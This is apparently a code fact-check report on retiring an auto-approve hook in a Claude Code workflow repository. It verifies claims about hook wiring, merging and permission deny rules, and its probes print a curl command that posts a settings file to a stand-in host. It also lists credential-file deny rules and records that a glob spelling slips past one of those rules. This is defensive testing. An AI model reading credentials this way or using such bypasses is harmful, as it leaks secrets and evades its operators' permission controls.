Commit: 71f3b57f

# Code Fact-Check Report

**Repository:** /workspace/.worktrees/wt-2026-12-24-retire-auto-approve-hook (claude-workflows)
**Commit:** 71f3b57f
**Replication:** k=1 (loop pass, decision 031)
**Scope:** `git diff main...HEAD` (full branch, base 105c7dc8), the commit message of 71f3b57f, and live text elsewhere that names the hook
**Checked:** 2026-12-24
**Total claims checked:** 30
**Summary:** 19 verified, 6 mostly accurate, 1 stale, 3 incorrect, 1 unverifiable

## Execution runs

Working directory of every run: `/tmp/claude-1000/s/408617057420/scratchpad/2026-12-24-retire-auto-approve-hook/r-fc` (called `R` below). Logs stay there because this review may add only one file to the worktree. Each `executed` claim names its run; command, exit code, time and log are here.

| Run | Command | Exit | Time (UTC) | Log |
|---|---|---|---|---|
| E1 | `bash reads.sh` (recounts, searches; read-only) | 0 | 2026-12-24T21:23:12Z | `R/reads.log` |
| E2 | `bash merge-exp.sh` (wiring tests, mutations, merge edge cases and `install.sh`, on a scratch export) | 0 | 2026-12-24T21:23:20Z | `R/merge-exp.log` |
| E3 | `bash probe.sh` (Claude Code 2.1.358, fake API, stub shell) | 0 | 2026-12-24T21:24:15Z | `R/probe.log` |
| E4 | `bash probe2.sh` (same harness, more shapes) | 0 | 2026-12-24T21:24:41Z | `R/probe2.log` |
| E5 | `bash probe3.sh` (same harness, `Read()` against `Bash()` deny on a stand-in file) | 0 | 2026-12-24T21:25:34Z | `R/probe3.log` |

E3 to E5 are true of Claude Code 2.1.358 in its default mode, headless. No model was called.

No claim matches an entry in `docs/reviews/hallucination-patterns.md`.

---

## Claim 1: "elan is fetched from its GitHub release at a pinned version, like git-delta above, and verified against per-arch SHA-256 digests pinned as build ARGs"

**Location:** `devcontainer-config/Dockerfile:421-422`
**Type:** Configuration
**Verdict:** Verified
**Confidence:** High
**Verification mode:** static
**Scope:** Covers the pinned version, the two digest ARGs, the check, and git-delta being pinned above; does not establish that git-delta is hash-checked (it is not) or that the image builds.
**Legibility-target:** for-orchestrator-synthesis

`devcontainer-config/Dockerfile:428-430` holds `ARG ELAN_VERSION=v4.2.4`, `ARG ELAN_SHA256_AMD64=…` and `ARG ELAN_SHA256_ARM64=…`, and `:442` runs `echo "${ELAN_SHA}  elan.tar.gz" | sha256sum -c - && \`. git-delta is pinned at `:89`, `ARG GIT_DELTA_VERSION=0.18.2`. (The RUN excerpt is one line; the layer continues to `:448` — read.)

**Evidence:** `devcontainer-config/Dockerfile:89-93`, `devcontainer-config/Dockerfile:428-448`, `devcontainer-config/devcontainer.json:42-44`

---

## Claim 2: "the release publishes no checksum asset to `sha256sum -c` against"

**Location:** `devcontainer-config/Dockerfile:422-423`
**Type:** Reference
**Verdict:** Unverifiable
**Confidence:** High
**Verification mode:** static
**Scope:** Covers nothing beyond the claim being carried over from the old comment; does not establish what the elan release holds.
**Legibility-target:** for-orchestrator-synthesis

The claim is about GitHub release assets, and this pass may not use the web. The old comment said the same: "the release publishes no checksum asset to `-c` against" (removed line in the diff). To verify: list the assets of elan v4.2.4.

**Evidence:** `devcontainer-config/Dockerfile:421-423`

---

## Claim 3: "What this record says about either is history; the rest stands."

**Location:** `docs/decisions/023-wire-hooks-from-the-image.md:179-180`
**Type:** Staleness
**Verdict:** Incorrect
**Confidence:** High
**Verification mode:** executed
**Scope:** Covers "the rest stands" against the merge program's behaviour; does not question that the parts on the hook and `shfmt` are history.
**Legibility-target:** for-author

Two other statements in the record do not stand, and this branch corrects the same statement in `hooks/wiring.json`:

- `docs/decisions/023-wire-hooks-from-the-image.md:43`: "Array subtraction is deep equality".
- `docs/decisions/023-wire-hooks-from-the-image.md:99`: "**Editing `wiring.json` strands the old entry.** Idempotency is by exact match on the".

Since FP-161 (95f5a86) the merge matches by location (`hooks/lib/wiring-merge.jq:19`, `# - A hook group is "ours" by PROVENANCE: every command in it runs something`). E2: with deep equality put back, test 10 (this removal) fails, so Amendment C's own removal depends on `:99` being false. No note in the record says so (paraphrased — no quote available because the claim covers absence of text; the record was read whole).

Precise version: "the rest stands, except that since FP-161 the merge matches our hook groups by where they live, so an edited or removed hook entry is no longer stranded."

**Evidence:** `docs/decisions/023-wire-hooks-from-the-image.md:43`, `docs/decisions/023-wire-hooks-from-the-image.md:99-101`, `docs/decisions/023-wire-hooks-from-the-image.md:176-180`, `hooks/lib/wiring-merge.jq:17-21`, run E2 (`R/merge-exp.log`)

---

## Claim 4: "the image's `shfmt` layer, which nothing else used. No hook approves a command any more."

**Location:** `docs/decisions/log.md:120`
**Type:** Architectural
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Scope:** Covers every file outside docs, archive and run data, and every decision the repository's hooks can emit; does not establish what other projects in the container used `shfmt` for.
**Legibility-target:** for-orchestrator-synthesis

E1's unrestricted search finds `shfmt` outside docs and archive in one old transcript under `runs/`. No `SHFMT` variable is left in `devcontainer-config/`, `scripts/` or `test/` (paraphrased — no quote available because the claim covers absence of matches). The only decisions emitted are in `hooks/guard-trusted-writes.py`: `emit("deny", …` and `emit("ask", …` (`:321`, `:325`, `:331`, `:726`, `:778`, `:786`); no hook emits `"allow"`.

**Evidence:** `hooks/guard-trusted-writes.py:321-331`, `hooks/guard-trusted-writes.py:726`, run E1 (`R/reads.log`)

---

## Claim 5: "In 30 days here the hook approved 8 of 65,154 shell commands, and all 8 run without it; of 600 real commands replayed outside `auto` mode with this project's rules, it saved none. It cost 0.1 to 0.2 s … about 1,800 lines"

**Location:** `docs/decisions/log.md:120`
**Type:** Reference
**Verdict:** Verified
**Confidence:** Medium
**Verification mode:** static
**Scope:** Covers agreement with the cited research, the line counts and the hook's July date; does not re-derive the transcript count or the replay, whose scripts were not kept.
**Legibility-target:** for-orchestrator-synthesis

`docs/working/research-2026-12-23-auto-approve-widening.md` says "It approved 8 of 65,154 shell commands, and Claude Code runs all 8 without it", "0 of 600 replayed with this project's rules" and "0.16 s as installed, 0.23 s as on main". The files were 1,073 and 759 lines at 105c7dc8, 1,832 together. The hook was added in 6818d3515, 2026-07-09 (the last two are paraphrased — no quote available because they are `wc -l` and `git log` output).

**Evidence:** `docs/working/research-2026-12-23-auto-approve-widening.md`, `docs/reviews/performance-review-2026-12-22-auto-approve-narrowing.md:33-34`

---

## Claim 6: "The hook could only answer "allow" or nothing, so no command starts running because it is gone."

**Location:** `docs/decisions/log.md:120`
**Type:** Invariant
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Scope:** Covers the hook's outputs as its header states them, 223 corpus commands and 129 stored pairs; does not cover `auto` mode, where the hook's "allow" stood in for the classifier.
**Legibility-target:** for-orchestrator-synthesis

The removed file's header says "The hook emits one decision, "allow", or nothing" and "exit 0 on any input Claude Code sends, else 0, 4 or 5, never 2" (`hooks/auto-approve-allowed-commands.sh` at 105c7dc8, ROLE). Neither data set holds a call that runs only without the hook (claims 9 and 11).

**Evidence:** `runs/retire-auto-approve-hook-2026-12-24/rerun.out.txt:11`, run E1 (`R/reads.log`)

---

## Claim 7: "A search of the whole tree for the name finds only the hook, its tests, the Dockerfile, and old records and run data."

**Location:** `docs/working/research-2026-12-24-retire-auto-approve-hook.md:15`
**Type:** Reference
**Verdict:** Mostly accurate
**Confidence:** High
**Verification mode:** static
**Scope:** Covers which files held `shfmt` at 105c7dc8; the conclusion that the hook was its one user is right.
**Legibility-target:** for-author

`git grep -il shfmt 105c7dc8`, leaving out docs, archive and runs, lists `README.md`, `devcontainer-config/Dockerfile` and `hooks/auto-approve-allowed-commands.sh`. The hook's test file never named it, and `README.md` did (paraphrased — no quote available because the evidence is a list of file names). Precise version: "only the hook, the README, the Dockerfile, and old records and run data".

**Evidence:** `README.md` at 105c7dc8, `docs/working/research-2026-12-24-retire-auto-approve-hook.md:15`

---

## Claim 8: "The merge drops every hook group whose commands all sit under the config dir's `hooks/`, then adds the current ones."

**Location:** `docs/working/research-2026-12-24-retire-auto-approve-hook.md:14`
**Type:** Behavioral
**Verdict:** Mostly accurate
**Confidence:** High
**Verification mode:** executed
**Scope:** Covers `PreToolUse`, the event this removal concerns, where the claim is true; does not hold for an event the wiring no longer carries.
**Legibility-target:** for-author

The program walks only the wiring's own events: `| reduce (($wiring.hooks // {}) | keys_unsorted[]) as $ev (` (`hooks/lib/wiring-merge.jq`; excerpt is one line, the program was read whole). E2 put one of our hooks under `SessionStart`, which the wiring does not carry, and it stayed. Precise version: "under each event the wiring carries, drops every hook group …".

**Evidence:** `hooks/lib/wiring-merge.jq`, `guides/bare-host-hook-wiring.md:50-52`, run E2 (`R/merge-exp.log`)

---

## Claim 9: the corpus table (6 / 128 / 71 / 16 / 0 / 2, 223 distinct calls, Claude Code 2.1.358)

**Location:** `docs/working/research-2026-12-24-retire-auto-approve-hook.md:29-36`
**Type:** Reference
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Scope:** Covers the table against the saved output and a recount from the raw session records; 221 of the 223 were issued, and the whole corpus was not issued again.
**Legibility-target:** for-orchestrator-synthesis

Running the author's `pairs.py` over the raw records gave the same tally as `runs/retire-auto-approve-hook-2026-12-24/rerun.out.txt:6-11`: "with hook RAN       without PROMPTED  16" and "not RAN with the hook, RAN without it: 0". The rows sum to 223. The earlier 168 also adds up (2+13+30+97+26 in `compare.out.txt`).

Command: `python3 -I ../corpus-run/pairs.py ../corpus-run/run.PJEeus`, cwd `R`, exit 0, 2026-12-24 21:26 UTC. Its output was read on screen and not saved; the author's saved copy is identical.

**Evidence:** `runs/retire-auto-approve-hook-2026-12-24/rerun.out.txt:5-28`, `runs/probe-rerun-2-1-354-2026-12-22/results/retest/compare.out.txt:1-5`, `/tmp/claude-1000/s/408617057420/scratchpad/2026-12-24-retire-auto-approve-hook/corpus-run/res/pairs.txt`

---

## Claim 10: "The 16 are: … two commands on two lines, …"

**Location:** `docs/working/research-2026-12-24-retire-auto-approve-hook.md:38`
**Type:** Behavioral
**Verdict:** Incorrect
**Confidence:** High
**Verification mode:** executed
**Scope:** Covers the "two commands on two lines" cause and the class it hides; the other listed causes (a variable, `$'…'`, a closed descriptor, a heredoc with a variable) were not isolated one by one.
**Legibility-target:** for-author

The corpus call is `ls -la⏎ls /tmp`. What asks is the path outside the workspace, not the second line. E4, allow rules for `cd`, `git`, `ls`, `touch`, no hook:

```
PROMPTED  'ls /tmp'
RAN       'ls -la\nls'
PROMPTED  'ls -la\nls /tmp'
RAN       'touch a\ntouch b'
PROMPTED  'cd /tmp'
RAN       'cd sub && ls'
PROMPTED  'cd sub && git log'
```

With the hook wired, all of these ran. Two consequences for the text:

- The list leaves out a class: a single allowed command that names a path outside the workspace (`ls /tmp`) asks again.
- "A folder change before another command" is too broad: `cd sub && ls` runs. It asks when the folder is outside the workspace, or when `git` follows (E4), or a writer such as `mv` follows (`rerun.out.txt:14`).

The 2026-12-23 research has the same row ("`ls -la` and `ls /tmp` on two lines"); it is an old record.

**Evidence:** `runs/retire-auto-approve-hook-2026-12-24/rerun.out.txt:12-29`, run E4 (`R/probe2.log`)

---

## Claim 11: "129 pairs over seven probes. 53 go from running to asking, 0 the other way."

**Location:** `docs/working/research-2026-12-24-retire-auto-approve-hook.md:40`
**Type:** Reference
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Scope:** Covers the stored 2.1.354 verdicts, paired by command; does not re-run those probes.
**Legibility-target:** for-orchestrator-synthesis

E1's recount printed `pairs 129 probes 7 RAN->not RAN 53 of which not PROMPTED 0 gained 0`. The pairs are p3, p4a, p4b, p8, p9, p10 and p10-absdeny, each `-realhook` probe against its twin.

**Evidence:** `runs/probe-rerun-2-1-354-2026-12-22/expected/retest-verdicts.tsv`, run E1 (`R/reads.log`)

---

## Claim 12: "the one group left with two hooks"; "That has been false since FP-161's fix … and this removal depends on it being false"

**Location:** `docs/working/research-2026-12-24-retire-auto-approve-hook.md:49-50`
**Type:** Architectural
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Scope:** Covers the group sizes in the wiring and the dependence on location matching; does not cover the exceptions in claims 8 and 13.
**Legibility-target:** for-orchestrator-synthesis

Only `UserPromptSubmit` holds two commands, `bash {{CLAUDE_DIR}}/hooks/batch-feedback-routing-reminder.sh` and `bash {{CLAUDE_DIR}}/hooks/dd-routing-reminder.sh` (`hooks/wiring.json`). In E2, with deep equality put back, tests 9 and 10 fail.

**Evidence:** `hooks/wiring.json:52-70`, `hooks/lib/wiring-merge.jq:17-21`, run E2 (`R/merge-exp.log`)

---

## Claim 13: "Happens only where the user put their own hook into our group, or with `CC_SKIP_HOOK_WIRING=1`, or after a hand merge" / "Anything but `0` means that …"

**Location:** `docs/working/research-2026-12-24-retire-auto-approve-hook.md:62`
**Type:** Error-handling
**Verdict:** Mostly accurate
**Confidence:** High
**Verification mode:** static
**Scope:** Covers when the old entry stays (also `:108`, and `guides/bare-host-hook-wiring.md:221-222`, "It stays wired only if"); the listed cases are real, the list is not complete.
**Legibility-target:** for-author

The entry also stays whenever the merge cannot run. In the container:

```sh
# devcontainer-config/link-claude-home.sh
    echo "link-claude-home: $SETTINGS is not valid JSON — refusing to touch it." >&2
...
      echo "link-claude-home: hook merge failed — $SETTINGS left unchanged." >&2
```

(excerpts from one if/else block — read to its end.) A missing `jq`, wiring file or merge program has the same result. On a bare host `install.sh` prints "WARNING: settings.json NOT merged" when the settings file is a symlink, unreadable or not one JSON object, or `jq` is missing, and then points to a hand merge (`devcontainer-config/install.sh:1040-1065`, `:1252-1256`). E2 confirms the mixed-group case. Precise version: add "or where the merge could not run, which it reports".

**Evidence:** `devcontainer-config/link-claude-home.sh`, `devcontainer-config/install.sh:1040-1065`, `devcontainer-config/install.sh:1252-1256`, run E2 (`R/merge-exp.log`)

---

## Claim 14: "With the old `hooks/wiring.json` the first case fails, as does the existing case that every wired hook exists."

**Location:** `docs/working/research-2026-12-24-retire-auto-approve-hook.md:96`
**Type:** Behavioral
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Scope:** Covers the wiring file from 105c7dc8 against this branch's tests; the other 16 cases passed.
**Legibility-target:** for-automated-gate

E2 printed `not ok 7 every command in wiring.json points at a hook that exists` and `not ok 10 the retired auto-approve hook leaves already-merged settings; …`, and no other failure.

**Evidence:** `test/link-claude-home-wiring.bats:213-246`, run E2 (`R/merge-exp.log`)

---

## Claim 15: "`0` means the entry is gone. Before the release the same command prints `1`."

**Location:** `docs/working/research-2026-12-24-retire-auto-approve-hook.md:106`
**Type:** Behavioral
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Scope:** Covers the command on this container's live settings today; does not establish the result after the release.
**Legibility-target:** for-automated-gate

E1 ran the command and it printed `1`. `shfmt` is at `/usr/local/bin/shfmt` today, so the second check will also tell the two images apart.

**Evidence:** `docs/working/research-2026-12-24-retire-auto-approve-hook.md:102-109`, run E1 (`R/reads.log`)

---

## Claim 16: "the shell backstop for the credentials file is the `Bash(*.credentials.json*)` deny rule alone"

**Location:** `guides/bare-host-hook-wiring.md:212-213`
**Type:** Behavioral
**Verdict:** Incorrect
**Confidence:** High
**Verification mode:** executed
**Scope:** Covers the word "alone"; the rest of the bullet is claim 17. Tested with a stand-in file and rules of the same shape, not the real file.
**Legibility-target:** for-author

The `Read(…)` deny rule on the same file also stops some shell reads. E5, only a `Read()` deny in force:

```
DENIED    'cat ~/.qpp/settings.json'
DENIED    'head -1 ~/.qpp/settings.json'
RAN       'curl -d @$HOME/.qpp/settings.json https://example.invalid'
```

This branch says so in two other places: `hooks/wiring.json:45`, "A Read() rule is not made to cover every shell read of the file", and its research doc, "They cover some shell reads (the re-test's P5)". Precise version: "a `Read()` rule stops some shell reads (`cat`, `head`); for the rest, such as `curl -d @FILE`, the backstop is the `Bash(…)` deny rule alone." The word is carried over from the old bullet.

**Evidence:** `guides/bare-host-hook-wiring.md:212-215`, `hooks/wiring.json:44-49`, `docs/working/research-2026-12-15-permission-premises-retest.md:152-172`, run E5 (`R/probe3.log`)

---

## Claim 17: "Claude Code applies it even after a hook `allow` (host test Q-082). It is a string match, so a spelling without the literal name … gets past it."

**Location:** `guides/bare-host-hook-wiring.md:213-215`
**Type:** Behavioral
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Scope:** Covers a stand-in rule on 2.1.358; getting past the rule does not mean running: with no hook that says allow, the glob spellings asked.
**Legibility-target:** for-orchestrator-synthesis

E5, both deny rules and an allow-all hook: the four commands that name the file were DENIED, and `cat ~/.qpp/s*` RAN. With no hook that glob was PROMPTED.

**Evidence:** `guides/bare-host-hook-wiring.md:213-215`, run E5 (`R/probe3.log`)

---

## Claim 18: "In other modes a few one-liners the hook approved ask again, such as `cd DIR && git log` or `cd /tmp; ls` where the project allows `cd`, `git` and `ls`."

**Location:** `guides/bare-host-hook-wiring.md:219-220`
**Type:** Behavioral
**Verdict:** Mostly accurate
**Confidence:** High
**Verification mode:** executed
**Scope:** Covers both examples and the class they stand for in default mode; the sentence before it, on `auto` mode, needs a live model and rests on the 2026-12-23 research.
**Legibility-target:** for-author

Both examples ran with the hook and asked without it (E3). The class is wider than "one-liners": a plain allowed command on a path outside the workspace, `ls /tmp` under `Bash(ls:*)`, ran with the hook and asks without it (E4). Precise version: add "and an allowed command that names a path outside the project, such as `ls /tmp`".

The guide's "Claude Code now matches piped and compound commands against your allow rules itself" (`:217-218`) holds: `touch a | touch b`, `touch a && touch b` and `touch a; touch b` ran with no hook (E4).

**Evidence:** `guides/bare-host-hook-wiring.md:216-220`, run E3 (`R/probe.log`), run E4 (`R/probe2.log`)

---

## Claim 19: "`install.sh` unwires it (its review shows an `UNWIRE hook:` line)."

**Location:** `guides/bare-host-hook-wiring.md:221`
**Type:** Behavioral
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Scope:** Covers a settings file as the old wiring merged it, this branch's wiring, and a "y"; does not cover the cases in claim 13.
**Legibility-target:** for-automated-gate

E2 ran the real `install.sh` in the suite's fake repository. The review printed `UNWIRE hook: "PreToolUse [Bash] bash …/.claude/hooks/auto-approve-allowed-commands.sh"`. Afterwards the settings held no such entry and the hook file was gone from the installed `hooks/`.

**Evidence:** `devcontainer-config/install.sh:1081`, run E2 (`R/merge-exp.log`)

---

## Claim 20: "then each shell command shows a non-blocking error for the missing file until you delete the entry"

**Location:** `guides/bare-host-hook-wiring.md:222-223`
**Type:** Error-handling
**Verdict:** Verified
**Confidence:** Medium
**Verification mode:** executed
**Scope:** Covers exit 127 and that the error neither blocks nor approves; does not establish what the interactive screen shows, since the headless stream held no error text.
**Legibility-target:** for-orchestrator-synthesis

`bash` on a missing file exited 127 (E2). With a missing hook wired, all five commands got the same verdicts as with no hook (E3).

**Evidence:** `guides/bare-host-hook-wiring.md:39-41`, run E2 (`R/merge-exp.log`), run E3 (`R/probe.log`)

---

## Claim 21: "keeps entries this file did not put there. Hook groups are matched by where their commands live, so a hook edited or removed below leaves an already-merged settings.json at the next run."

**Location:** `hooks/wiring.json:25-27`
**Type:** Behavioral
**Verdict:** Mostly accurate
**Confidence:** High
**Verification mode:** executed
**Scope:** Covers hook groups and, as true, the next sentence on permission rules (a rule the wiring dropped stayed in E2); the comment does point to `wiring-merge.jq` for the exact rules.
**Legibility-target:** for-author

True for this removal. E2 shows three exceptions:

- A hook under an event the wiring no longer carries stays.
- A hook of ours in a group the user added to stays, and `live-verify-gate.sh` is then wired twice.
- A user's own hook that lives under the config dir's `hooks/` is dropped, though this file did not put it there. That is possible on a bare host; in the container `hooks/` is a link to the image.

The guide already states the first: "a group of ours under an event the wiring no longer has stays until you remove it" (`guides/bare-host-hook-wiring.md:51-52`). Precise version: "a group whose commands all run from this config dir's hooks/ is replaced, under each event listed below".

**Evidence:** `hooks/lib/wiring-merge.jq:15-34`, `guides/bare-host-hook-wiring.md:50-52`, run E2 (`R/merge-exp.log`)

---

## Claim 22: "Every hook here is non-blocking EXCEPT guard-trusted-writes.py … and live-verify-gate.sh … Decision 023 says how to opt out"

**Location:** `hooks/wiring.json:31-36`
**Type:** Behavioral
**Verdict:** Verified
**Confidence:** High
**Verification mode:** static
**Scope:** Covers the exits and decisions of all eight wired hooks; does not count `claude-config-audit.sh`'s exit 2, which comes after the edit, as blocking.
**Legibility-target:** for-orchestrator-synthesis

`hooks/live-verify-gate.sh:253` is `exit 2`, and the guard emits "deny" and "ask". The reminders and usage hooks end in `exit 0`, `hooks/web-taint-mark.py:90` in `sys.exit(0)`. `hooks/claude-config-audit.sh:121` is `exit 2` on `PostToolUse`; its header says "The edit itself has already happened; nothing is blocked". The opt-out is at `docs/decisions/023-wire-hooks-from-the-image.md:45`, "**`CC_SKIP_HOOK_WIRING=1`** skips the merge entirely."

**Evidence:** `hooks/live-verify-gate.sh:253`, `hooks/claude-config-audit.sh:13-18`, `hooks/claude-config-audit.sh:121`, `hooks/web-taint-mark.py:90`, `hooks/log-usage.sh:91`, `hooks/log-usage-post.sh:72`, `hooks/batch-feedback-routing-reminder.sh:98`, `hooks/dd-routing-reminder.sh:56`

---

## Claim 23: "a hook 'ask' would silently override permissions.deny (Claude Code issue #39344)"

**Location:** `hooks/wiring.json:39-40`
**Type:** Staleness
**Verdict:** Stale
**Confidence:** High
**Verification mode:** static
**Scope:** Covers headless runs on 2.1.347 to 2.1.354; this branch did not change these lines, and the guard's behaviour stays correct either way.
**Legibility-target:** for-orchestrator-synthesis

The stored verdicts read `p1-ask-deny … DENIED`: with a hook "ask" and a deny rule, the deny won. The branch's research doc says this and gives the reason it was left: "Not touched here: another build is changing the guard." That reason covers the guard file, not `hooks/wiring.json`, which this branch edits. The brief asks that this comment "still tells the truth" (criterion 1).

**Evidence:** `runs/probe-rerun-2-1-354-2026-12-22/expected/retest-verdicts.tsv`, `docs/working/research-2026-12-15-permission-premises-retest.md:15`, `docs/working/research-2026-12-24-retire-auto-approve-hook.md:114`

---

## Claim 24: "A Read() rule is not made to cover every shell read of the file … this rule refuses any command that names it … It holds even when a hook says allow"

**Location:** `hooks/wiring.json:44-49`
**Type:** Behavioral
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Scope:** Covers a stand-in rule and file on 2.1.358, including the `curl -d @$HOME/…` shape; does not cover split spellings, which the 2.1.354 run found denied.
**Legibility-target:** for-orchestrator-synthesis

E5: under the `Read()` deny alone, `curl -d @$HOME/.qpp/settings.json …` RAN. With the `Bash()` deny it was DENIED, also with an allow-all hook. A glob got past the rule.

**Evidence:** `hooks/wiring.json:44-49`, run E5 (`R/probe3.log`)

---

## Claim 25: "a stale version of one of our groups is replaced, not duplicated", and its history

**Location:** `test/link-claude-home-wiring.bats:185-201`
**Type:** Behavioral
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Scope:** Covers what the case tests and the A7 history as commit 95f5a86 records it; that commit reproduced the double group and does not say it was seen in a live session.
**Legibility-target:** for-orchestrator-synthesis

E2: the case passes, and fails when deep equality replaces location matching. Commit 95f5a86 says "The merge subtracted "ours" by deep equality against the current wiring" and "yields TWO Bash groups and fires auto-approve-allowed-commands.sh twice".

**Evidence:** `test/link-claude-home-wiring.bats:185-211`, run E2 (`R/merge-exp.log`)

---

## Claim 26: "the retired auto-approve hook leaves already-merged settings; the user's own Bash hook stays (Q-475)"

**Location:** `test/link-claude-home-wiring.bats:213`
**Type:** Behavioral
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Scope:** Covers both halves of the name; the case does not cover a user's hook inside our group.
**Legibility-target:** for-automated-gate

E2: the case passes on the branch. It fails with the old wiring, with deep equality, and when the merge also drops foreign groups (`not wired exactly once: bash /user/own.sh`).

**Evidence:** `test/link-claude-home-wiring.bats:213-246`, run E2 (`R/merge-exp.log`)

---

## Claim 27: "The PreToolUse groups as the last wiring that carried the hook merged them"

**Location:** `test/link-claude-home-wiring.bats:214`
**Type:** Reference
**Verdict:** Mostly accurate
**Confidence:** High
**Verification mode:** static
**Scope:** Covers the fixture against the wiring at 105c7dc8; the omission does not change what the case proves.
**Legibility-target:** for-author

The fixture has two of that wiring's three `PreToolUse` groups. It leaves out `"matcher": "Skill|Read|Agent"` with `log-usage.sh` (still at `hooks/wiring.json`, `PreToolUse`). Precise version: "The two PreToolUse groups that match Bash, as …".

**Evidence:** `test/link-claude-home-wiring.bats:214-230`, `hooks/wiring.json:72-104`

---

## Claim 28: "Read(.credentials.json) is the only other rule on that file and it is not made to cover every shell read. Claude Code applies this one even after a hook says allow"

**Location:** `test/link-claude-home-wiring.bats:305-307`
**Type:** Behavioral
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Scope:** Covers the shipped deny list and the behaviour on a stand-in file.
**Legibility-target:** for-orchestrator-synthesis

The deny list names the file twice, `"Read(/{{CLAUDE_DIR}}/.credentials.json)"` and `"Bash(*.credentials.json*)"` (`hooks/wiring.json`, `permissions.deny`). The behaviour is claim 24's.

**Evidence:** `hooks/wiring.json`, run E5 (`R/probe3.log`)

---

## Claim 29: commit message of 71f3b57f

**Location:** `71f3b57f` (commit message)
**Type:** Behavioral / Reference
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Scope:** Covers its statements on piped commands, the merge, the bats case, "0 of 223 … 16 that ask again", `shfmt`, FP-161 and the 1,832 lines; does not cover the promised next image build. Two of the 223 calls were not issued.
**Legibility-target:** for-orchestrator-synthesis

"Claude Code now matches piped and compound commands against allow rules itself": E4, claim 18. "the merge has matched hook groups by location since FP-161": claim 12. "shfmt had no other user": claim 4. "0 of 223 calls that start running and 16 that ask again": claim 9. "a bats case shows it, with the hook file absent and a user's own Bash hook kept": claim 26.

**Evidence:** `71f3b57f`, run E2 (`R/merge-exp.log`), run E4 (`R/probe2.log`)

---

## Claim 30: completeness: no live text describes the hook as present

**Location:** `docs/working/research-2026-12-24-retire-auto-approve-hook.md:5`
**Type:** Staleness
**Verdict:** Verified
**Confidence:** Medium
**Verification mode:** executed
**Scope:** Covers README, guides, hooks, scripts, skills, workflows, patterns, `devcontainer-config/` and tests, searched by name and by wording such as "approval hook" or a count of hooks; does not cover the owner-facing trackers below, which the brief leaves to the dev cycle.
**Legibility-target:** for-orchestrator-synthesis

What is left names the hook as removed, or speaks of any such hook (`hooks/guard-trusted-writes.py:719`, `# "deny" wins over any auto-approve hook's "allow"`). The research doc's "For the dev cycle" names Q-098 only. Three tracker items also rest on the hook:

- `docs/working/watching.md:351`, watch Q-492 (re-run probes when Claude Code moves past 2.1.354): "also re-run `trust-matrix.sh.txt` … the auto-approve hook now copies how Claude Code decides that a folder is trusted".
- `docs/roadmap.md:357-360`: "Claude Code can drop a whole settings file the hook accepts."
- `docs/roadmap.md:361-363`: "The hook reads project settings from its working directory's git root."

**Evidence:** `hooks/guard-trusted-writes.py:719`, `guides/bare-host-hook-wiring.md:216`, `docs/working/watching.md:351`, `docs/roadmap.md:357-363`, run E1 (`R/reads.log`)

---

## Claims Requiring Attention

### Incorrect
- **Claim 3** (`docs/decisions/023-wire-hooks-from-the-image.md:179-180`): "the rest stands" covers `:43` and `:99`, which say an edited entry is stranded. That has been false since FP-161. Name the exception.
- **Claim 10** (`docs/working/research-2026-12-24-retire-auto-approve-hook.md:38`): two lines run natively; the path outside the workspace is what asks. The list also misses the single command `ls /tmp`.
- **Claim 16** (`guides/bare-host-hook-wiring.md:212-213`): the `Bash(…)` rule is not the shell backstop "alone"; the `Read()` rule denies `cat` and `head` of the file.

### Stale
- **Claim 23** (`hooks/wiring.json:39-40`): the #39344 premise is false on 2.1.347 to 2.1.354. Known, unchanged by this branch, and named in its research doc.

### Mostly Accurate
- **Claim 7** (`docs/working/research-2026-12-24-retire-auto-approve-hook.md:15`): the README named `shfmt`; the hook's tests did not.
- **Claim 8** (`docs/working/research-2026-12-24-retire-auto-approve-hook.md:14`): add "under each event the wiring carries".
- **Claim 13** (`docs/working/research-2026-12-24-retire-auto-approve-hook.md:62`, `:108`; `guides/bare-host-hook-wiring.md:221-222`): the entry also stays where the merge could not run.
- **Claim 18** (`guides/bare-host-hook-wiring.md:219-220`): add an allowed command on a path outside the project, such as `ls /tmp`.
- **Claim 21** (`hooks/wiring.json:25-27`): only whole groups of ours, under events still listed, leave; a user's own hook under the config dir's `hooks/` is dropped.
- **Claim 27** (`test/link-claude-home-wiring.bats:214`): two of the three `PreToolUse` groups.

### Unverifiable
- **Claim 2** (`devcontainer-config/Dockerfile:422-423`): needs the asset list of the elan v4.2.4 release.

## Goal-Alignment Note

- **Success criterion:** A report saved to docs/reviews/code-fact-check-report-2026-12-24-retire-auto-approve-hook.md, structured per the code-fact-check skill.
- **Answered:** all seven listed items and the commit message; the tests, the merge, the installer's review and the permission claims were executed.
- **Out of scope:** the image build, `auto` mode (needs a live model), the interactive screen, and the 30-day transcript count, which was compared with its source only.
- **Escalate:** an untracked `shared1.txt` sits in the worktree root and must not be committed. For the dev cycle: watch Q-492 and two roadmap ideas rest on the removed hook (claim 30).
